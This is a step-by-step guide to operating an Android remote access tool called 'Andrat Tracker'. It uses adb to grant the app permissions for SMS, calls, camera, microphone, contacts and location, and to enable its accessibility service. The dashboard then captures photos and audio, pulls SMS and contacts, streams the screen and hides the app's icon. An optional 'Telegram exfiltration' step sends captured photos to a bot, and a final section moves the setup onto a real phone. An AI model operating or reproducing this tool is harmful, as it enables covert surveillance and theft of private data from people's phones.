# 🧪 Test Andrat Tracker Yourself (Easy Guide)

You only need this laptop. No phone required — we'll use the Android emulator.

---

## Step 1 — Start the control server (keep this terminal open)

```sh
cd ~/Documents/projects/AndratV2
python3 server/server.py
```

You should see:
```
Andrat server on http://0.0.0.0:8765/
MQTT broker on :1883
```

> Don't close this terminal. The phone/emulator needs it running.

---

## Step 2 — Open the control panel

Open your browser and go to:

👉 **http://localhost:8765/**

You'll see the dashboard. It will say "Waiting for telemetry…" — that's normal for now.

---

## Step 3 — Start the emulator

```sh
~/Android/Sdk/emulator/emulator -avd Medium_Phone_API_37.0 -gpu swiftshader -camera-back emulated -camera-front emulated
```

Wait ~1 minute until you see the Android home screen. (Keep this terminal open too.)

---

## Step 4 — Install the app

Open a **new** terminal:

```sh
cd ~/Documents/projects/AndratV2
~/Android/Sdk/platform-tools/adb install -r dist/andrat-tracker.apk
```

Wait for `Success`.

---

## Step 5 — Grant permissions (one command does it all)

```sh
A=~/Android/Sdk/platform-tools/adb
for perm in ACCESS_FINE_LOCATION ACCESS_COARSE_LOCATION CAMERA RECORD_AUDIO READ_SMS RECEIVE_SMS SEND_SMS READ_CALL_LOG CALL_PHONE ANSWER_PHONE_CALLS READ_CONTACTS READ_PHONE_STATE READ_PHONE_NUMBERS BODY_SENSORS POST_NOTIFICATIONS; do $A shell pm grant com.andrat.tracker android.permission.$perm 2>/dev/null; done
$A shell settings put secure enabled_accessibility_services com.andrat.tracker/.AndratAccessibilityService
$A shell settings put secure accessibility_enabled 1
$A emu geo fix 77.2090 28.6139
```

---

## Step 6 — Start tracking

On the emulator screen, tap **Andrat Tracker** → scroll down → tap **Start tracking**.

Now go back to your browser dashboard. Within ~15 seconds you should see the device appear with location, battery, and model. 🎉

---

## Step 7 — Try the fun stuff

In the dashboard, pick the device, then click buttons:

| Button | What happens |
|---|---|
| 📸 Take photo | Photo appears under **Uploads** |
| 🎙 Record audio | Audio clip appears under **Uploads** |
| 📍 Location now | Fresh GPS ping in the event log |
| SMS inbox / Contacts / Installed apps | JSON files under **Uploads** |
| 📳 Vibrate / 🔔 Ring | Emulator vibrates/rings |
| 🎬 Start live stream | Then click **View live screen** (needs consent tap on emulator) |
| Hide icon | App disappears from home screen; use **Show icon** to bring it back |

---

## Optional: Telegram exfiltration

1. Open Telegram, talk to **@BotFather**, create a bot → copy the token.
2. Message your new bot once, then get your chat ID from:
   `https://api.telegram.org/bot<TOKEN>/getUpdates`
3. In the app: paste token + chat ID → **Save Telegram + test send**.
4. Photos taken after that also arrive in your Telegram chat. 📩

## Optional: MQTT instant commands

In the app, set **Broker host** to `10.0.2.2` (emulator) or your laptop's LAN IP (real phone), then Stop/Start tracking. Commands now arrive instantly instead of waiting for the 15s poll.

---

## Real phone instead of emulator?

1. Plug the phone in via USB, enable **Developer options → USB debugging**.
2. Run: `./setup.sh` — installs, grants everything, tries Device Owner.
3. In the app, set the server URL to your laptop's IP (e.g. `http://192.168.1.10:8765`), tap **Start tracking**.

---

## Something not working?

- **Dashboard stays empty** → server terminal must be running, and tap **Start tracking** on the device.
- **Photo/audio missing** → emulator needs `-camera-back emulated` (Step 3).
- **Notification access** → open the app → *Enable Notification access* and toggle Andrat Tracker on.
